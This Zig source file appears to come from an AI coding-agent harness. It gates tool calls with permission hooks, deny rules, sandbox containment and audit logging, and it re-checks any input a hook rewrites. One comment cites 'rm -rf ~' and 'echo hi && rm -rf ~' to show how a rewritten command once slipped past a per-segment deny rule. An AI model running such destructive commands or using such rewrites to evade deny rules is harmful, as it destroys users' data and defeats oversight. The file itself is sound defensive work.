/// `deny > defer > ask > allow`.
pub const PreToolHookAction = enum { none, allow, ask, deferred, deny };

pub fn preToolHookAction(result: hooks_mod.HookRunResult) PreToolHookAction {
    if (result.blocked or result.permission == .deny) return .deny;
    return switch (result.permission) {
        .allow => .allow,
        .ask => .ask,
        .deferred => .deferred,
        .deny => .deny,
        .none => .none,
    };
}

/// Is a `permissionDecision: "defer"` honoured in THIS session?
///
/// Documented scope, verbatim: Claude Code "honors `"defer"` only in
/// non-interactive mode with the `-p` flag, and only when Claude makes a
/// single tool call in the turn". So four conditions, each checked here:
///
///   - **Nobody to ask.** There is no host to hand a pending call back to in
///     an interactive terminal session, and none either in a child run whose
///     `ask` is answered by the human sitting at the parent
///     (`approval_delegate`).
///   - **The turn the host is waiting on.** "`"defer"` ends the turn so the
///     tool can be resumed later" -- which is only an answer when the turn
///     being ended is the run's own. A child runtime (an Agent/Task subagent,
///     a forked skill, a background agent) ends only ITS turn, inside the
///     parent's, and `AgentRuntime.spawnSubagent` frees the child's traces
///     without merging them, so `firstDeferredTraceIndex` on the parent never
///     sees the deferral: no `deferred_tool_use` is emitted anywhere,
///     `stop_reason` stays `end_turn`, the parent carries on, and the call is
///     silently skipped -- neither handed back to a host nor refused. The two
///     conditions above cannot catch that: in a `-p` run
///     `AgentRuntime.delegableApprover` returns null, so every child inherits
///     the root turn's exact `interactive == false` /
///     `approval_delegate == null` shape. See `ToolExecContext.is_root_turn`.
///   - **One call this round.** "Several tool calls at once: `"defer"` is
///     ignored with a warning and the tool proceeds through the normal
///     permission flow." A deferral is a whole-turn outcome, and a round that
///     asked for three calls has no single pending call to name.
///     `round_tool_calls` is 0 at every call site with no model round behind
///     it, which this reads as "not the documented shape" -- the conservative
///     direction.
///   - **A call the host can NAME.** "The `deferred_tool_use` field carries
///     the tool's id, name, and input", and that id is the model's own
///     `tool_use` id. A call zcode synthesized for itself has none: the
///     bare-shell direct dispatch feeds the user's prompt straight to `Bash`
///     before the first model request. Deferring that would end the turn
///     around a pending call no host could resume, and (since it happens
///     first) would do it in place of the model's real call.
///
/// Where it is NOT honoured, `resolvePreToolHookAction` downgrades the
/// decision to `.ask` rather than to `.none`. See that function for why.
fn deferDecisionHonoured(ctx: ToolExecContext) bool {
    return !ctx.interactive and
        ctx.approval_delegate == null and
        ctx.is_root_turn and
        ctx.round_tool_calls == 1 and
        ctx.wire_call_id.len > 0;
}

/// The PreToolUse action this session will actually act on: `preToolHookAction`
/// plus the documented scope of `defer`.
///
/// A `defer` this session cannot honour becomes `.ask`, not `.none`. The docs
/// say the reference "logs a warning and ignores the hook result", which lets
/// the call through the normal permission flow -- and that flow includes a
/// matching allow RULE, so an ignored `defer` can become a silent approval.
/// `.ask` is the strictly tighter reading and is itself a documented
/// PreToolUse outcome: an interactive session asks the human (who is right
/// there, which is why the decision is scoped away from them in the first
/// place), and an unattended run refuses, because an `ask` with nobody to ask
/// is already a refusal everywhere else in this gate. A hook that deliberately
/// withheld approval never turns into an approval on the way through.
fn resolvePreToolHookAction(ctx: ToolExecContext, action: PreToolHookAction) PreToolHookAction {
    if (action != .deferred) return action;
    return if (deferDecisionHonoured(ctx)) .deferred else .ask;
}

/// What a deferred call's trace reports as its output. The turn ends on it, so
/// this text is never sent back to the model as a `tool_result` the model acts
/// on -- it is what a human reading the `--print` text output, the transcript
/// or the audit record sees in place of a tool result.
///
/// A fixed sentence, carrying none of the hook's `permissionDecisionReason`:
/// that field is "written to the debug log only" for a `defer`.
pub const DEFERRED_TOOL_OUTPUT = "Deferred: a PreToolUse hook handed this tool call back to the host application. It did not run.";

fn runHooksWithTrustPrompt(allocator: std.mem.Allocator, cwd: []const u8, ask_user_fn: ?agent_runtime.AskUserPromptFn, ask_user_ctx: ?*anyopaque, hook_ctx: hooks_mod.HookContext) !hooks_mod.HookRunResult {
    var hook_result = try hooks_mod.run(allocator, hook_ctx);
    if (!(hook_result.blocked and hook_result.trust_path != null and ask_user_fn != null and ask_user_ctx != null)) {
        return hook_result;
    }

    const trust_path = hook_result.trust_path.?;
    const question = try std.fmt.allocPrint(
        allocator,
        "Trust workspace hook {s}? The current fingerprint will be saved for future runs.",
        .{trust_path},
    );
    defer allocator.free(question);

    const answer = try ask_user_fn.?(ask_user_ctx.?, allocator, question, &.{ "trust", "block" });
    defer allocator.free(answer);
    if (!std.ascii.eqlIgnoreCase(answer, "trust")) return hook_result;

    const trust_msg = try security_mod.allowHook(allocator, cwd, trust_path);
    allocator.free(trust_msg);
    hook_result.deinit(allocator);
    return hooks_mod.run(allocator, hook_ctx);
}

/// hooks-permissions-01: fire the `PermissionRequest` lifecycle hook
/// immediately before the user is actually about to be prompted for a tool
/// call ("When a tool call needs a permission decision"). `reason` is the same
/// human-readable context already shown to the human approver, so a configured
/// hook sees exactly what the user is being asked to approve.
///
/// Returns the hook's result so the caller can honour the decision it carries;
/// the caller OWNS it and must `deinit`. Null when the hook run itself failed
/// -- a broken hook never decides the call, it just leaves the prompt alone.
/// Interpret the result with `permissionRequestHookAction`, never by reading
/// `blocked`: exit code 2 is explicitly "not read as a decision" on this event.
fn firePermissionRequestHook(ctx: ToolExecContext, tool_name: []const u8, tool_args: []const u8, reason: []const u8) ?hooks_mod.HookRunResult {
    return hooks_mod.run(ctx.allocator, .{
        .event = .permission_request,
        .cwd = ctx.cwd,
        .tool_name = tool_name,
        .tool_args = tool_args,
        .reason = reason,
        .session_id = ctx.session_id,
        .transcript_path = ctx.transcript_path,
        .prompt_id = ctx.prompt_id,
        .agent_id = ctx.agent_id,
        .mcp_ctx = @ptrCast(ctx.mcp),
        .permission_mode = effectiveApprovalMode(ctx),
    }) catch null;
}

/// What a `PermissionRequest` hook's `decision` object dictates for the prompt
/// that was about to happen.
pub const PermissionRequestAction = enum {
    /// The hook said nothing (or nothing legible): prompt as before.
    none,
    /// `decision.behavior: "allow"` -- grant the permission without prompting.
    allow,
    /// `decision.behavior: "deny"` -- refuse the call.
    deny,
};

/// Derived purely from the hook result so it is directly unit-testable.
///
/// `ask` is not one of the documented `behavior` values, and this hook fires
/// precisely because a prompt is already pending, so it is folded into
/// `.none`: "ask again" is what happens anyway.
pub fn permissionRequestHookAction(result: ?hooks_mod.HookRunResult) PermissionRequestAction {
    const r = result orelse return .none;
    if (!r.ran) return .none;
    return switch (r.permission) {
        .allow => .allow,
        .deny => .deny,
        // `defer` is not one of the documented `decision.behavior` values
        // either, and this hook fires only when a prompt is already pending:
        // folding it in with `.ask` keeps the prompt, which a non-interactive
        // run then refuses. The deferral proper is a `PreToolUse` decision and
        // is answered above the permission engine, never here.
        .ask, .deferred, .none => .none,
    };
}

/// hooks-permissions-14: the decision a `PermissionRequest` hook returned,
/// resolved against the rules, at a gate that was about to prompt.
///
/// Documented (hooks#permissionrequest-decision-control): `behavior: "allow"`
/// grants the permission, `behavior: "deny"` refuses it with `message` as the
/// reason, and `updatedInput` (allow only) "modifies the tool's input
/// parameters before execution. Replaces the entire input object". The same
/// section states a hook "can't approve what a deny rule refuses" and that the
/// modified input "is re-evaluated against deny and ask rules" -- so a rewrite
/// that lands on a deny rule is refused here instead of executed.
const PermissionRequestVerdict = union(enum) {
    /// Nothing was decided: carry on to the approver.
    proceed,
    /// Run the call. The payload is `decision.updatedInput`, already flattened
    /// into the arg dialect, or null to keep the arguments the model proposed.
    /// It borrows from the `HookRunResult` the caller is keeping alive.
    allow: ?[]const u8,
    /// Refuse the call, reporting this reason. Borrowed the same way.
    deny: []const u8,
};

/// Re-run every gate that judges a call's ARGUMENTS against an authorizer's
/// `updatedInput`, returning the reason the rewrite is refused, or null when it
/// clears all of them.
///
/// Both authorizers that can rewrite a call go through here: a
/// `PermissionRequest` hook's `decision.updatedInput` and a
/// `--permission-prompt-tool` verdict's `updatedInput`. Neither is more
/// trusted than the other -- a prompt tool is an external process named on the
/// command line -- so one re-check serves both rather than the newer arm
/// arriving without the gates the older one has.
///
/// Four gates in `executeToolCall` judge the arguments, and every one of them
/// has already run -- against the arguments the MODEL sent -- by the time a
/// hook is asked anything:
///
///   * the sandbox's directory-containment check (`authorizeToolYoloDirs`),
///   * the policy risk classification whose `.BLOCKED` is the admin-owned
///     refusal no permission mode switches off,
///   * the per-segment rule aggregation for a compound Bash command
///     (`segmentedBashPermission`), and
///   * the whole-args rule decision (`decideWithMcpTarget`).
///
/// Honouring a rewrite that cleared only the LAST of those let a hook `allow`
/// execute arguments that had passed none of the others. With a
/// `deny Bash(rm:*)` rule, `rm -rf ~` proposed by the model is caught
/// segment-wise -- and the byte-identical `echo hi && rm -rf ~` a hook rewrote
/// the call into was not, because the whole string starts with `echo` and
/// matches no rule. Same shape for a `Write` whose `file_path` the rewrite
/// pointed outside the workspace: containment had already run on the path the
/// model proposed. The documented contract is that the modified input "is
/// re-evaluated against deny and ask rules" and that a hook "can't approve
/// what a deny rule refuses"; a per-segment deny rule is a deny rule.
///
/// Every gate is re-entered as a PREDICATE -- no hook fires again, nothing
/// prompts, nothing recurses into `executeToolCall` -- so one rewrite gets one
/// re-check and a rewriting hook cannot loop.
fn rewrittenArgsRefusal(
    ctx: ToolExecContext,
    tool_name: []const u8,
    mcp_target: ?[]const u8,
    args: []const u8,
    rewritten: []const u8,
) !?[]const u8 {
    // Containment first, in the order `executeToolCall` runs these, so a
    // rewrite that leaves the workspace is reported as such rather than as
    // whatever a rule happens to say about it.
    var oob_storage: [1][]const u8 = undefined;
    const sandbox_decision = sandbox_mod.authorizeToolBounds(
        ctx.cfg.sandbox,
        ctx.cwd,
        toolBounds(ctx, tool_name, rewritten, &oob_storage),
        tool_name,
        rewritten,
        ctx.yolo_mode,
    );
    if (!sandbox_decision.allowed) {
        if (sandbox_decision.worktree_isolation) {
            return "the approved updatedInput targets the main checkout, which this worktree-isolated session may not edit";
        }
        return "the approved updatedInput is refused by the sandbox";
    }

    // `blocked_tool` / `blocked_shell_pattern` from the enterprise policy
    // file. Classified under both names the call answers to, exactly as the
    // gate does, so an `mcp_invoke` wrapper cannot be rewritten into a
    // blocked MCP target either.
    if (mostRestrictiveRisk(
        ctx.policy.classifyTool(tool_name, rewritten),
        if (mcp_target) |t| ctx.policy.classifyTool(t, rewritten) else null,
    ) == .BLOCKED) {
        return "the approved updatedInput is blocked by policy";
    }

    // The path-safety floor's verdict rides to the handler on
    // `ctx.path_safety_approved`, which is a true statement about the paths
    // the user was actually shown. A rewrite that names a sensitive path the
    // original did not was never in any of those prompts, so the floor must
    // not step aside for it. Only the ADDED paths are refused: a rewrite that
    // keeps the approved path and changes something else is still honoured.
    if (ctx.path_safety_approved) {
        var new_buf: [approval_mod.max_path_safety_hits]approval_mod.PathSafetyHit = undefined;
        var old_buf: [approval_mod.max_path_safety_hits]approval_mod.PathSafetyHit = undefined;
        const new_hits = approval_mod.pathSafetyVerdicts(tool_name, rewritten, &new_buf);
        const old_hits = approval_mod.pathSafetyVerdicts(tool_name, args, &old_buf);
        for (new_hits) |hit| {
            var approved = false;
            for (old_hits) |old| {
                if (std.mem.eql(u8, old.path, hit.path)) approved = true;
            }
            if (!approved) {
                return "the approved updatedInput names a sensitive path no path-safety prompt covered";
            }
        }
    }

    const rules = ctx.permission_rules orelse return null;

    // The bash-side verdict, exactly the one `segmentedBashPermission` runs,
    // so a rewrite cannot reach a denied command segment OR a file a
    // `Read`/`Edit` deny rule covers. Only `.deny` refuses here: a hook
    // answering a permission request is entitled to answer an `ask`, which is
    // what the documented re-evaluation "against deny and ask rules" means on
    // this path, but no answer of its may clear a deny.
    if (matchesToolName(tool_name, &.{ "shell", "Bash", "bash" })) {
        if (arg_parse.getArg(rewritten, "command")) |command| {
            if (try bash_segment_permission.verdictFor(ctx.allocator, rules, ctx.cwd, tool_name, command)) |verdict_in| {
                var verdict = verdict_in;
                defer verdict.deinit(ctx.allocator);
                if (verdict.decision == .deny) {
                    return if (std.mem.eql(u8, verdict.reason, bash_segment_permission.REASON_FILE_RULE_DENY))
                        "the approved updatedInput names a file a deny permission rule covers"
                    else
                        "the approved updatedInput has a command segment refused by a deny permission rule";
                }
            }
        }
    }

    if (decideWithMcpTarget(rules, ctx.mcp, ctx.cwd, tool_name, mcp_target, rewritten)) |decided| {
        if (decided.action == .deny) {
            return "the approved updatedInput is refused by a deny permission rule";
        }
    }

    return null;
}

fn permissionRequestVerdict(
    ctx: ToolExecContext,
    result: ?hooks_mod.HookRunResult,
    tool_name: []const u8,
    mcp_target: ?[]const u8,
    args: []const u8,
) !PermissionRequestVerdict {
    switch (permissionRequestHookAction(result)) {
        .none => return .proceed,
        .deny => {
            const r = result.?;
            const reason = r.permission_reason orelse
                (if (r.output.len > 0) r.output else "denied by PermissionRequest hook");
            return .{ .deny = reason };
        },
        .allow => {
            const rewritten = result.?.updated_input orelse {
                applyHookPermissionUpdates(ctx, result.?);
                return .{ .allow = null };
            };
            // Re-run the argument-dependent gates on the REWRITTEN input. A
            // hook may not smuggle past any of them by rewriting the
            // arguments -- see `rewrittenArgsRefusal` for which gates and why.
            if (try rewrittenArgsRefusal(ctx, tool_name, mcp_target, args, rewritten)) |reason| {
                // Refused: the hook approved arguments that do not clear a
                // gate, so this is not an `allow` any more and its session
                // updates do not travel with it.
                return .{ .deny = reason };
            }
            applyHookPermissionUpdates(ctx, result.?);
            return .{ .allow = rewritten };
        },
    }
}

/// Apply the `updatedPermissions` entries a `PermissionRequest` hook attached
/// to the `allow` it just gave: "For `"allow"` only: array of permission
/// update entries to apply, such as adding an allow rule or changing the
/// session permission mode".
///
/// This is the only thing in the whole contract that can pre-approve a
/// FOLLOWING call, which is what makes it the one field an unattended run
/// cannot do without: without it a hook has to be re-consulted for every
/// single call, and a hook written to answer once denies the second.
///
/// Called only on the `allow` arm, and only after `rewrittenArgsRefusal` has
/// passed, so the entries ride with a verdict that really is an approval.
/// `hooks.foldPermissionRequestDecision` has already dropped the field for any
/// other behavior and any other event, so the "for `allow` only" rule is
/// enforced twice over.
///
/// Best-effort and deliberately silent about failure: a malformed or
/// un-appliable entry must not turn the hook's approval into a refusal. The
/// entries that WERE applied are recorded in the audit log, because a
/// session-wide permission change nobody can see afterwards is its own
/// defect.
fn applyHookPermissionUpdates(ctx: ToolExecContext, result: hooks_mod.HookRunResult) void {
    const raw = result.permission_updates orelse return;
    const sink = ctx.permission_updates orelse return;
    const applied = permission_updates_mod.apply(ctx.allocator, raw, sink);
    if (!applied.any()) return;
    // JSON like every other payload, so it survives privacy mode with its
    // counts and parses in a SIEM.
    const note = std.fmt.allocPrint(ctx.allocator, "{f}", .{std.json.fmt(.{
        .source = "PermissionRequest hook updatedPermissions",
        .rules = applied.rules,
        .mode_changes = applied.modes,
        .directories = applied.directories,
        .skipped = applied.skipped,
    }, .{})}) catch return;
    defer ctx.allocator.free(note);
    ctx.audit.log("permission_update", note) catch {};
}

/// What the APPROVER's own `updatedInput` resolves to for a call it just
/// approved.
///
/// The second authorizer with a documented rewrite affordance: "To change the
/// input, add `updatedInput` to the allow object" (the
/// `--permission-prompt-tool` contract). `ApprovalPromptFn` returns a bare
/// yes/no, so the rewrite travels on the handler and is collected here, right
/// after the approval, and then joins the hook arm's seam -- the `override`
/// argument `runApprovedToolTrace` already substitutes into the call.
const ApproverRewrite = union(enum) {
    /// Nothing rewrote the call, or this authorizer cannot rewrite one.
    none,
    /// Run the call with these arguments instead of the model's. OWNED by the
    /// caller, which must free it.
    args: []u8,
    /// The rewrite does not clear a gate it has to clear. Deny the call: the
    /// authorizer approved arguments that are refused, not the ones the model
    /// proposed.
    refused: []const u8,
};

/// True when the authorizer this run would reach for a prompt is the
/// `--permission-prompt-tool` relay -- a program the operator named, with no
/// person behind it. See `ApprovalHandler.prompt_tool`; the stdin fallback
/// `rewritingApprover` omits is a person, so omitting it cannot flip this
/// answer.
fn promptReachesPromptTool(ctx: ToolExecContext) bool {
    const handler = rewritingApprover(ctx) orelse return false;
    return handler.prompt_tool;
}

/// The authorizer this run would reach for a prompt (every handler-shaped one:
/// the SDK host relay, the `--permission-prompt-tool` relay, a parent's
/// delegate, a front-end handler). Mirrors `effectiveApproval`'s precedence
/// exactly, so a property is only ever read off the handler that actually
/// answered -- the `updatedInput` rewrite below, and `prompt_tool` above.
fn rewritingApprover(ctx: ToolExecContext) ?ApprovalHandler {
    if (noApprovalSurface(ctx)) return null;
    if (ctx.sdk_relay) |relay| return relay;
    // bench-r14: the same branch `effectiveApproval` grew, in the same place.
    // It has to be here, not just there: a child runtime's answer comes from
    // its parent's authorizer, and if that authorizer attached an
    // `updatedInput` this is the only place it is read back. Without the
    // branch the rewrite is silently dropped and the call runs with the
    // model's original arguments -- which is not what was approved.
    if (ctx.approval_delegate) |d| return d;
    if (!ctx.interactive) return null;
    return ctx.approval_handler;
}

/// Collect and re-validate the rewrite the authorizer attached to the approval
/// it just gave. Call this ONLY after an approval the authorizer was ACTUALLY
/// asked for (`approval.prompted`) -- see `runApprovedHonouringRewrite`.
///
/// Reading the slot after an approval nobody was asked for is how a rewrite
/// ends up on the wrong call: the handler clears it on every new decision and
/// on every `setPending` stamp, but a code path that reaches an authorized
/// call without doing either -- the parallel read-only batch, which talks to
/// `executeToolCall` directly -- would otherwise read back the verdict of
/// whatever call was prompted last. The read is single-use on the relay side
/// as well, so even a path that forgets this rule can only ever consume a
/// rewrite once.
fn approverRewrite(
    ctx: ToolExecContext,
    tool_name: []const u8,
    mcp_target: ?[]const u8,
    args: []const u8,
) !ApproverRewrite {
    const handler = rewritingApprover(ctx) orelse return .none;
    const readFn = handler.updatedInput orelse return .none;
    const raw = readFn(handler.ctx) orelse return .none;
    const flattened = try hooks_mod.flattenUpdatedInput(ctx.allocator, raw) orelse return .none;
    errdefer ctx.allocator.free(flattened);
    // Same re-evaluation the hook arm gets: an external authorizer may not
    // rewrite a call past the sandbox, the enterprise policy, the path-safety
    // floor or a deny rule either.
    if (try rewrittenArgsRefusal(ctx, tool_name, mcp_target, args, flattened)) |reason| {
        ctx.allocator.free(flattened);
        return .{ .refused = reason };
    }
    return .{ .args = flattened };
}

/// Run a call the gate has just approved, honouring any `updatedInput` the
/// authorizer attached to that approval and refusing the call when the rewrite
/// does not clear the argument gates.
///
/// Every prompt site in `executeToolCall` ends this way -- the PreToolUse
/// hook's `ask` arm, the `requiresUserInteraction` gate and the generic tail --
/// so the collect / re-validate / substitute sequence lives here once instead
/// of three times. (`permissionRuleGate` answers with a verdict rather than a
/// trace, so it carries the rewrite on `RuleGateVerdict.updated_args` and the
/// caller substitutes it.)
///
/// Takes the whole `Decision`, not just its state, because only
/// `decision.prompted` says whether the authorizer was asked anything about
/// THIS call. The generic tail reaches this function for every approval it
/// hands out, including the ones no authorizer saw -- a LOW-tier read under
/// `default`, a `tiered-auto` MEDIUM, `--auto-approve-high`, yolo -- and for
/// those there is no verdict to read a rewrite off. Reading it anyway meant
/// substituting the LAST prompted call's rewrite into an auto-approved one.
fn runApprovedHonouringRewrite(
    ctx: ToolExecContext,
    effective_name: []const u8,
    mcp_target: ?[]const u8,
    args: []const u8,
    risk: types.RiskTier,
    approval: approval_mod.Decision,
    start: i64,
    pre_hook: *hooks_mod.HookRunResult,
    tool_use_id: []const u8,
) !ToolTrace {
    if (!approval.prompted) {
        return runApprovedToolTrace(ctx, effective_name, args, risk, approval.state, start, pre_hook, tool_use_id, null);
    }
    switch (try approverRewrite(ctx, effective_name, mcp_target, args)) {
        .refused => |reason| return approverRewriteDenyTrace(ctx, effective_name, args, risk, start, reason),
        .none => return runApprovedToolTrace(ctx, effective_name, args, risk, approval.state, start, pre_hook, tool_use_id, null),
        .args => |owned| {
            defer ctx.allocator.free(owned);
            return runApprovedToolTrace(ctx, effective_name, args, risk, approval.state, start, pre_hook, tool_use_id, owned);
        },
    }
}

/// The finished, already-logged refusal trace for an authorizer that approved
/// a call with a rewrite one of the argument gates refuses.
///
/// `.excluded_by_docs`: a safety gate refused the rewritten arguments after an
/// authorizer had said yes. That is a gate blocking a call, in the same family
/// as a deny rule and a `PreToolUse` block, and nothing to do with auto mode.
fn approverRewriteDenyTrace(
    ctx: ToolExecContext,
    name: []const u8,
    args: []const u8,
    risk: types.RiskTier,
    start: i64,
    reason: []const u8,
) !ToolTrace {
    const output = try std.fmt.allocPrint(ctx.allocator, "denied by the permission authorizer: {s}", .{reason});
    notePermissionDenial(ctx, name, args, output, .excluded_by_docs);
    const trace = try buildToolTrace(ctx.allocator, name, args, risk, .denied, false, 0, output);
    logToolInvocationRecord(ctx.allocator, ctx.audit, ctx.cloud_telemetry_opt_in, ctx.control_plane_url, ctx.control_plane_token, trace, start, start, 1);
    return trace;
}

/// The finished, already-logged refusal trace for a `PermissionRequest` hook's
/// `behavior: "deny"`.
///
/// `.excluded_by_docs`: a hook blocked the call. The docs exclude that case
/// with `PreToolUse` as the example, and the reason generalises -- the hook
/// that made the decision already knows it made it, so reporting it back as an
/// auto-mode denial tells an audit log something untrue. (This used to read
/// "`PermissionDenied` fires too: that event's whole job is to observe a
/// denial whatever produced it", which is the assumption the docs contradict.)
fn permissionRequestDenyTrace(
    ctx: ToolExecContext,
    name: []const u8,
    args: []const u8,
    risk: types.RiskTier,
    start: i64,
    reason: []const u8,
) !ToolTrace {
    const output = try std.fmt.allocPrint(ctx.allocator, "denied by PermissionRequest hook: {s}", .{reason});
    notePermissionDenial(ctx, name, args, output, .excluded_by_docs);
    const trace = try buildToolTrace(ctx.allocator, name, args, risk, .denied, false, 0, output);
    logToolInvocationRecord(ctx.allocator, ctx.audit, ctx.cloud_telemetry_opt_in, ctx.control_plane_url, ctx.control_plane_token, trace, start, start, 1);
    return trace;
}

/// What produced a refusal. The one thing `PermissionDenied` turns on, and
/// deliberately a parameter rather than something inferred from the reason
/// text: the refusal strings are user-facing prose and change freely.
const DenialOrigin = enum {
    /// The effective permission MODE's own verdict: no rule matched, nobody
    /// was asked, and the mode decided. In `auto` mode this is zcode's stand-in
    /// for the documented "auto mode classifier denies a tool call" -- the only
    /// origin the hook covers.
    mode_verdict,
    /// A deny rule matched, a hook blocked the call, or the person declined a
    /// permission dialog. The docs name all three as cases the hook does not
    /// run for, so the refusal is recorded without firing it.
    excluded_by_docs,
};

/// Which origin an `approval.evaluate` refusal has.
///
/// `Decision.prompted` is "true only when `evaluate` actually invoked
/// `prompt_cb` for THIS call", which is exactly the line the docs draw: a
/// refusal that came back from a prompt is "you deny a permission dialog" and
/// the hook must not run; a refusal with nobody asked is the mode deciding on
/// its own. The approval STATE cannot answer this -- `.denied` covers both --
/// which is the whole reason that field exists.
fn denialOrigin(approval: approval_mod.Decision) DenialOrigin {
    return if (approval.prompted) .excluded_by_docs else .mode_verdict;
}

/// Record a refused tool call: always on the stream-json/result surfaces,
/// and -- only for an auto-mode denial -- on the `PermissionDenied` hook.
///
/// The hook's scope is narrow and explicit: "Runs when the auto mode
/// classifier denies a tool call", and "The hook doesn't run when you deny a
/// permission dialog, when a `PreToolUse` hook blocks a call, or when a `deny`
/// rule matches." zcode used to fire it on every refusal, which told a fleet's
/// audit log that auto mode had blocked a call its own rules blocked -- the
/// one reading that makes the event useless for the job it exists for, since
/// `reason` is then the only way to tell a policy verdict from a config line
/// and nothing says it must be parseable.
///
/// So two gates, both required:
///   * `origin` must be the mode's own verdict. A deny rule, a `PermissionRequest`
///     hook's `behavior: "deny"`, an argument gate refusing an authorizer's
///     rewrite, and a declined prompt are each one of the excluded cases.
///   * the session's effective mode must be `auto`. zcode has no cloud
///     classifier (see `permission_decision.Mode`), so `auto` is a documented
///     approximation of ask-on-tier -- but it is still the mode whose refusals
///     this event reports, and a `default`-mode refusal is not an auto-mode
///     denial under any reading.
///
/// What does NOT narrow is the refusal itself. The call stays denied in every
/// case, and `permission_events.instance.emit` fires for all of them: that is
/// what feeds the stream-json `permission_denied` messages and the result
/// envelope's `permission_denials` list, which are not hooks and have no such
/// exclusions. This narrows a hook, never a refusal.
///
/// Best-effort and side-effect only, UNLIKE `firePermissionRequestHook` -- the
/// tool is already denied by the time this fires, so a hook here cannot change
/// the outcome, only observe/log/notify it. `PermissionDenied` has no
/// documented decision object of its own beyond `retry`, which is exactly the
/// difference: the event that fires *before* the decision can make one, the
/// event that fires *after* it cannot.
fn notePermissionDenial(
    ctx: ToolExecContext,
    tool_name: []const u8,
    tool_args: []const u8,
    reason: []const u8,
    origin: DenialOrigin,
) void {
    // Every refusal funnels through here, so this is also where the SDK
    // output layer is told about it: "With `--output-format stream-json`,
    // denials appear as `permission_denied` system messages, and the final
    // result message lists them in `permission_denials`." The result
    // envelope's half is built from the finished turn's traces; this is what
    // puts the refusal on the wire while the run is still going.
    //
    // Deliberately before the hook, and independent of it: the denial already
    // happened, and a consumer must hear about it whether or not anybody
    // configured a `PermissionDenied` hook. Nothing is subscribed in a run
    // with no stream-json consumer, so it costs a null check.
    permission_events.instance.emit(.{
        .tool_name = tool_name,
        .tool_args = tool_args,
        .reason = reason,
        .permission_mode = effectiveApprovalMode(ctx),
    });
    if (origin != .mode_verdict) return;
    if (permission_decision.modeFromString(effectiveApprovalMode(ctx)) != .auto) return;
    var result = hooks_mod.run(ctx.allocator, .{
        .event = .permission_denied,
        .cwd = ctx.cwd,
        .tool_name = tool_name,
        .tool_args = tool_args,
        .reason = reason,
        .session_id = ctx.session_id,
        .transcript_path = ctx.transcript_path,
        .prompt_id = ctx.prompt_id,
        .agent_id = ctx.agent_id,
        .mcp_ctx = @ptrCast(ctx.mcp),
        .permission_mode = effectiveApprovalMode(ctx),
    }) catch return;
    result.deinit(ctx.allocator);
}

fn toolExecErrorTrace(
    ctx: ToolExecContext,
    name: []const u8,
    args: []const u8,
    risk: types.RiskTier,
    approval_state: types.ApprovalState,
    start: i64,
    err: anyerror,
    tool_use_id: []const u8,
) !ToolTrace {
    const end = clock.nowSeconds();
    // No `errdefer` on `output`: `buildToolTrace` below takes ownership and
    // frees it on any of its own internal errors (see the ownership-handoff
    // note at `runApprovedToolTrace`'s), and nothing between here and that
    // call can return an error -- the hook helper reports failure as null and
    // the concat below degrades rather than propagating.
    var output = try std.fmt.allocPrint(ctx.allocator, "tool execution error: {s}", .{@errorName(err)});
    // hooks-permissions-01: a thrown dispatch-layer error is "the tool threw
    // an error" -- the first clause of the documented PostToolUseFailure
    // trigger. This path previously fired NO hook of either kind.
    //
    // Its `additionalContext` is folded into the output the caller returns,
    // because the tool output IS the delivery point the docs name for this
    // event ("next to the tool result"). Discarding it here, as this used to,
    // meant a hook that fired correctly and answered correctly still told the
    // model nothing.
    if (firePostToolUseFailureHook(ctx, name, args, output, tool_use_id, (end - start) * 1000)) |context| {
        defer ctx.allocator.free(context);
        if (std.fmt.allocPrint(ctx.allocator, "{s}\n\n[{s} hook]\n{s}", .{
            output,
            hooks_mod.eventName(.post_tool_use_failure),
            context,
        })) |next| {
            ctx.allocator.free(output);
            output = next;
        } else |_| {}
    }
    const trace = try buildToolTrace(ctx.allocator, name, args, risk, approval_state, false, (end - start) * 1000, output);
    logToolInvocationRecord(ctx.allocator, ctx.audit, ctx.cloud_telemetry_opt_in, ctx.control_plane_url, ctx.control_plane_token, trace, start, end, 1);
    return trace;
}

/// hooks-permissions-01: see `toolExecErrorTrace`'s call site. Non-blocking:
/// the tool call has already unrecoverably failed by the time this runs, so
/// there is nothing left to gate and a blocking outcome is ignored.
///
/// NOT side-effect-only, though. It returns the hook's
/// `hookSpecificOutput.additionalContext` -- owned by the caller, null when
/// the hook offered none -- because that field's documented delivery point for
/// this event is "next to the tool result", and the tool result is exactly
/// what the caller is about to build. `error_text` doubles as both
/// `tool_output` and the `error` field a hook script inspects.
///
/// hooks-permissions-09: `tool_use_id` (the same synthesized id PreToolUse
/// saw for this call, from `runApprovedToolTrace`'s only caller) and
/// `duration_ms` (elapsed since dispatch started) round out the documented
/// PostToolUseFailure fields.
fn firePostToolUseFailureHook(ctx: ToolExecContext, tool_name: []const u8, tool_args: []const u8, error_text: []const u8, tool_use_id: []const u8, duration_ms: i64) ?[]u8 {
    var result = hooks_mod.runEvent(ctx.allocator, .{
        .event = .post_tool_use_failure,
        .cwd = ctx.cwd,
        .tool_name = tool_name,
        .tool_args = tool_args,
        .tool_output = error_text,
        .tool_success = false,
        .session_id = ctx.session_id,
        .transcript_path = ctx.transcript_path,
        .prompt_id = ctx.prompt_id,
        .agent_id = ctx.agent_id,
        .mcp_ctx = @ptrCast(ctx.mcp),
        .permission_mode = effectiveApprovalMode(ctx),
        .tool_use_id = tool_use_id,
        .duration_ms = @intCast(@max(@as(i64, 0), duration_ms)),
    }) catch return null;
    defer result.deinit(ctx.allocator);
    // Prefer the explicit `hookSpecificOutput.additionalContext`; a hook that
    // merely printed something non-empty on stdout is carried too, which is
    // what `HookRunResult.output` holds for this event.
    const text = result.additional_context orelse result.output;
    if (text.len == 0) return null;
    return ctx.allocator.dupe(u8, text) catch null;
}

/// hooks-permissions-03: true for the tool names that write file content
/// (reference FileChanged trigger set). Read-only tools (Read/Grep/Glob/...)
/// and non-file tools never fire this event.
fn isFileMutatingTool(name: []const u8) bool {
    return std.mem.eql(u8, name, "Write") or
        std.mem.eql(u8, name, "Edit") or
        std.mem.eql(u8, name, "MultiEdit") or
        std.mem.eql(u8, name, "NotebookEdit");
}

/// hooks-permissions-03: fire `FileChanged` after a file-mutating tool call
/// genuinely wrote to disk. `file_path` is read straight out of the already-
/// dispatched call's own args (file_path/notebook_path/path, covering every
/// mutating tool's schema); a call this function cannot find a path for
/// (should not happen for the four tools it is gated on) is silently
/// skipped rather than firing a hook with no file_path. `event` is "add" for
/// Write (creates-or-overwrites; approximated as "add" since zcode does not
/// stat the file beforehand to distinguish create from overwrite) and
/// "change" for Edit/MultiEdit/NotebookEdit (which only ever modify an
/// existing file). Best-effort and non-blocking by construction, like every
/// other post-hoc observability event in this file.
